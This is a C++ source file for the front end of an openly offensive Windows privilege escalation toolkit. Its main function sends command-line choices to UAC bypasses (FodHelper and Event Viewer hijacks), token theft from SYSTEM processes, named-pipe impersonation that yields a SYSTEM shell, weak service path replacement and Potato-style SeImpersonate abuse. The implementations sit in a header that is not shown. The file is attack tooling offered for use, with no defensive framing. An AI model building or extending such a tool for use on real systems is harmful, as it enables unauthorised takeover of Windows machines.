// language: C++17, file: main.cpp, target: Windows 10/11, MSVC
// Windows Privilege Escalation toolkit — UAC bypass, token theft, service abuse

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <iostream>
#include <string>
#include "privesc.h"

static void EnableAnsi()
{
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD m; GetConsoleMode(h, &m);
    SetConsoleMode(h, m | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
}

static void PrintBanner()
{
    printf("\033[96m"
           " ____       _       _____\n"
           "|  _ \\ _ __(_)_   _| ____|___  ___\n"
           "| |_) | '__| \\ \\ / /  _| / __|/ __|\n"
           "|  __/| |  | |\\ V /| |___\\__ \\ (__\n"
           "|_|   |_|  |_| \\_/ |_____|___/\\___|\n"
           "\033[0m\n"
           "Windows Privilege Escalation Toolkit\n\n");
}

static void Usage(const char* arg0)
{
    printf("Usage: %s <technique> [args]\n\n", arg0);
    printf("Techniques:\n");
    printf("  uac-fodhelper     UAC bypass via FodHelper registry hijack\n");
    printf("  uac-eventvwr      UAC bypass via Event Viewer COM hijack\n");
    printf("  token-steal <pid> Steal token from SYSTEM process\n");
    printf("  named-pipe        Named pipe impersonation -> SYSTEM shell\n");
    printf("  service-abuse     Weak service binary path replacement\n");
    printf("  token-impersonate SeImpersonatePrivilege -> SYSTEM (Potato)\n");
    printf("  whoami            Show current token and privileges\n\n");
}

int main(int argc, char* argv[])
{
    EnableAnsi();
    PrintBanner();

    if (argc < 2) { Usage(argv[0]); return 0; }

    std::string tech = argv[1];

    if (tech == "whoami") {
        PrintCurrentToken();
        return 0;
    }

    if (tech == "uac-fodhelper") {
        printf("\033[96m[*]\033[0m UAC bypass: FodHelper registry hijack\n");
        bool ok = UACBypassFodHelper(argc > 2 ? argv[2] : "cmd.exe");
        return ok ? 0 : 1;
    }

    if (tech == "uac-eventvwr") {
        printf("\033[96m[*]\033[0m UAC bypass: Event Viewer COM hijack\n");
        bool ok = UACBypassEventvwr(argc > 2 ? argv[2] : "cmd.exe");
        return ok ? 0 : 1;
    }

    if (tech == "token-steal") {
        DWORD pid = argc > 2 ? (DWORD)atoi(argv[2]) : 0;
        if (!pid) {
            printf("\033[91m[!] Provide target PID (e.g. a SYSTEM process)\033[0m\n");
            return 1;
        }
        printf("\033[96m[*]\033[0m Stealing token from PID %lu...\n", pid);
        return TokenSteal(pid) ? 0 : 1;
    }

    if (tech == "named-pipe") {
        printf("\033[96m[*]\033[0m Named pipe impersonation...\n");
        return NamedPipeEscalation() ? 0 : 1;
    }

    if (tech == "service-abuse") {
        printf("\033[96m[*]\033[0m Scanning for weak service binary paths...\n");
        return ServiceAbuse() ? 0 : 1;
    }

    if (tech == "token-impersonate") {
        printf("\033[96m[*]\033[0m SeImpersonatePrivilege escalation (Potato-style)...\n");
        return TokenImpersonation() ? 0 : 1;
    }

    printf("\033[91m[!] Unknown technique: %s\033[0m\n", tech.c_str());
    Usage(argv[0]);
    return 1;
}
